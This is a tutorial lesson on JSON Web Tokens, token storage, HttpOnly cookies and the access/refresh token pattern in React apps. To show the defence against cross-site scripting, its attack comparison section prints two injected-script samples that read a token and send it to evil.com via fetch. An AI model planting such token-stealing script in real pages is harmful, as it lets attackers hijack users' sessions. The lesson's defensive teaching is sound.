# Tokens and Cookies

Lesson 5 — JWT, authentication, and where to store tokens

---

## What Is a Token (JWT)?

A JSON Web Token (JWT, pronounced "jot") is a signed piece of data that carries claims about a user. It's a compact, URL-safe way to represent information that can be verified and trusted.

Think of it like a concert wristband. When you buy a ticket, the staff gives you a wristband with your name and access level printed on it. You wear it, and any security guard can glance at it and know you have access — without checking a computer.

A JWT has three parts separated by dots:

```
eyJhbGciOiJIUzI1NiJ9.eyJ1c2VySWQiOiIxMjM0NSJ9.SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c
```

That looks like gibberish, but it's actually three Base64-encoded segments:

1. **Header** — algorithm used to sign (e.g., `HS256`), token type
2. **Payload** — the data: user ID, role, expiration time, etc.
3. **Signature** — proves the token is authentic and hasn't been tampered with

> **Security note:** JWTs are **NOT encrypted** — anyone can decode the payload by Base64-decoding it. The signature only proves it hasn't been modified. Never put secrets (passwords, API keys) in a JWT payload.

## JWT Structure

```
┌─────────────────┐     ┌─────────────────┐     ┌─────────────────┐
│     Header      │  .  │     Payload     │  .  │    Signature    │
│                 │     │                 │     │                 │
│ {               │     │ {               │     │ HMAC-SHA256(    │
│   "alg": "HS256"│     │   "userId":     │     │   header +      │
│ }               │     │     "12345"     │     │   payload,      │
│                 │     │ }               │     │   secret_key    │
└─────────────────┘     └─────────────────┘     │ )               │
                                                 └─────────────────┘
  Algorithm + Type      User data + expiry        Proves authenticity

                    Server signs this
                    Client presents token

            The server can verify this without a database lookup
```

> **Key insight:** The server can verify a JWT by recomputing the signature with its secret key. If the signature matches, the token is valid. No database lookup needed — that's what makes JWTs **stateless**.

## Why Not Just Session IDs?

| | Session ID (Cookie) | JWT (Cookie) |
|---|---|---|
| **What's stored** | Random ID in cookie | Signed data in cookie |
| **Server stores** | Full session data | Nothing (stateless) |
| **Verification** | Look up in DB/cache | Verify signature |
| **Scalability** | Hard (shared store needed) | Easy (no shared state) |
| **Revocation** | Easy (delete from store) | Hard (must wait for expiry) |

Session IDs work well for traditional server-rendered apps. JWTs shine in **distributed systems** — microservices, serverless functions, mobile apps — where there's no central session store.

## Where to Store Tokens — The Critical Decision

Once you decide to use JWTs, the most important question is: *where do you store them on the client?* This choice has huge security implications.

### Option A: localStorage ❌

- Accessible via `localStorage.getItem('token')`
- Vulnerable to **XSS**: any injected JS can steal it
- Simple to implement
- **NOT recommended for auth tokens**

### Option B: HttpOnly Cookie ✅

- Invisible to JavaScript entirely
- Browser sends it automatically with every request
- Protected from XSS attacks
- **RECOMMENDED for auth tokens**

> **The rule of thumb:** If the token is for **authentication**, always use an HttpOnly cookie. If the token is non-sensitive (like a user preference or feature flag), localStorage is fine.

## The React Auth Pattern with HttpOnly Cookies

Here's the complete flow for a React app using HttpOnly cookies for authentication. Notice how React never sees or stores the token — the browser handles everything.

```
React App (Browser)                    Server (API)
      |                                      |
      |-- 1. POST /api/login --------------> |
      |                                      |
      | <-- 2. Set-Cookie: token=eyJ... ----- |
      |     (HttpOnly)                       |
      |                                      |
      |  [Cookie Jar - HttpOnly]             |
      |  JavaScript cannot read this!        |
      |                                      |
      |-- 3. GET /api/data (auto) ---------> |
      |                                      |
      | <-- 4. Server verifies JWT --------- |
      |     returns data                     |
      |                                      |
      |-- 5. POST /api/logout -------------> |
      |                                      |
      | <-- 6. Set-Cookie: token=; Max-Age=0 |
      |     (clear)                          |

  React never stores the token — the browser handles it all
```

### React Code

The key detail: `credentials: 'include'` tells the browser to send cookies with cross-origin requests too.

```js
// Login
const handleLogin = async (email, password) => {
  const res = await fetch('/api/login', {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ email, password }),
    credentials: 'include' // important for cookies
  });
  // Server sets HttpOnly cookie — React doesn't see it
  if (res.ok) navigate('/dashboard');
};

// Any authenticated request
const fetchData = async () => {
  const res = await fetch('/api/data', {
    credentials: 'include' // cookie sent automatically
  });
  return res.json();
};

// Logout
const handleLogout = async () => {
  await fetch('/api/logout', { credentials: 'include' });
  // Server clears the cookie
};
```

> **Key insight:** React doesn't need to store the token, read the token, or pass the token. The browser automatically attaches the cookie to every request. This is the entire point of HttpOnly cookies.

## Access Token + Refresh Token Pattern

If an attacker steals an auth token, you want it to be useless quickly. The solution: use two tokens with different lifetimes.

```
Access Token                          Refresh Token
Expires in 15 minutes                 Expires in 7 days
Used for every API request            Used only to get new access tokens
HttpOnly cookie                       HttpOnly cookie

         When access token expires:
              POST /api/refresh ─────> Refresh Token validates
              <──── New access token returned
```

Both cookies, both HttpOnly:

- **Short-lived access token** (15 min) — used for API requests
- **Longer-lived refresh token** (7 days) — used only when access token expires
- When the access token expires, React calls `/api/refresh` — the refresh cookie is sent automatically, and the server returns a new access token cookie
- If the refresh token is stolen, it expires in a few days — limiting the damage

> **Key insight:** The refresh token is like a spare key stored in a safe. You only use it when your primary key (access token) stops working, and it expires on its own schedule. Both are HttpOnly cookies.

## Attack Comparison: localStorage vs HttpOnly Cookie

Here's what happens when an attacker injects malicious JavaScript (XSS) into your page:

### localStorage Attack ❌

```html
<script>
// Attacker injects this script
const token = localStorage.getItem('token');
fetch('https://evil.com/steal?token=' + token);
</script>
```

**Result:** Token stolen instantly. Attacker can impersonate the user.

### HttpOnly Cookie Attack ✅

```html
<script>
// Attacker injects this script
const token = document.cookie; // HttpOnly cookies
// are NOT here! Empty or only non-auth cookies.
fetch('https://evil.com/steal?token=' + token);
</script>
```

**Result:** Token is invisible to JavaScript. Attack fails.

The `HttpOnly` flag means the cookie is **completely invisible** to `document.cookie` and any JavaScript. The browser sends it with HTTP requests, but JavaScript cannot read it — period.

## Check Yourself

1. **Why are JWTs NOT considered encrypted?**
   - They use weak encryption algorithms | **Anyone can Base64-decode the payload — the signature only prevents tampering** | They don't use HTTPS | The payload is compressed, not encrypted
   - Answer: JWTs use Base64 encoding (readable) with a signature (tamper-proof). The payload is visible.

2. **Why is HttpOnly a better choice than localStorage for storing auth tokens?**
   - HttpOnly cookies are faster | localStorage has a size limit | **HttpOnly cookies are invisible to JavaScript, blocking XSS theft** | HttpOnly cookies work offline
   - Answer: HttpOnly cookies cannot be read by `document.cookie` or any JavaScript.

3. **In React, what does `credentials: 'include'` do in a fetch call?**
   - Sends the user's password with the request | **Tells the browser to include cookies with the request** | Adds a JWT token to the Authorization header | Enables caching of the response
   - Answer: The `credentials: "include"` option is what ensures cookies are sent with the request.

## Key Takeaways

- A JWT is a signed (not encrypted) token: header, payload, signature.
- JWTs are **stateless** — the server verifies without a database lookup.
- Session IDs: server stores data, cookie holds the key. JWTs: all data is in the token itself.
- **Never store auth tokens in localStorage** — use HttpOnly cookies.
- The React Auth Pattern: server sets the cookie, React uses `credentials: 'include'`, browser handles the rest.
- Access + Refresh pattern: short-lived access token + long-lived refresh token, both HttpOnly cookies.
- XSS attacks can steal localStorage tokens but **cannot touch HttpOnly cookies**.

---

**Primary sources:**
[MDN: Using HTTP cookies](https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies) — the definitive reference for cookie mechanics.
[JWT.io: Introduction](https://jwt.io/introduction) — official JWT documentation covering structure and verification.

[← Previous: Cookies vs Storage](0004-cookies-vs-storage.md) | [Next: Cookie Debugging →](0006-cookie-debugging.md)
